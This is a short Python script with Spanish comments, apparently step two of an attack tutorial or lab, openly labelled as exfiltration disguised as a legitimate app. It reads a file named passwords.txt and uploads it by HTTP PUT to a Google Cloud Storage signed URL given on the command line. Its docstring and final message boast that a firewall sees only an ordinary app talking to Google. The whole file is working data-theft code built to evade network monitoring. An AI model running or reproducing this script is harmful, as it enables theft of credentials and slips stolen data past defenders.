#!/usr/bin/env python3
"""agente_gcs.py — Paso 2: exfiltración con disfraz de "app legítima"

Sube passwords.txt a Cloud Storage con una signed URL.
Sin credenciales en el código: la URL ES la credencial (vive 1 hora).
Para el firewall esto es una app cualquiera hablando con Google.

Uso:  python3 agente_gcs.py "https://storage.googleapis.com/...signed..."
"""
import sys
import urllib.request

if len(sys.argv) < 2:
    print("uso: python3 agente_gcs.py <signed-url>")
    sys.exit(1)

URL = sys.argv[1]
datos = open("passwords.txt", "rb").read()

req = urllib.request.Request(URL, data=datos, method="PUT",
                             headers={"Content-Type": "text/plain"})
urllib.request.urlopen(req)

print(f"[+] {len(datos)} bytes subidos a storage.googleapis.com")
print("[*] tu firewall acaba de ver… una app usando Google. Nada más.")
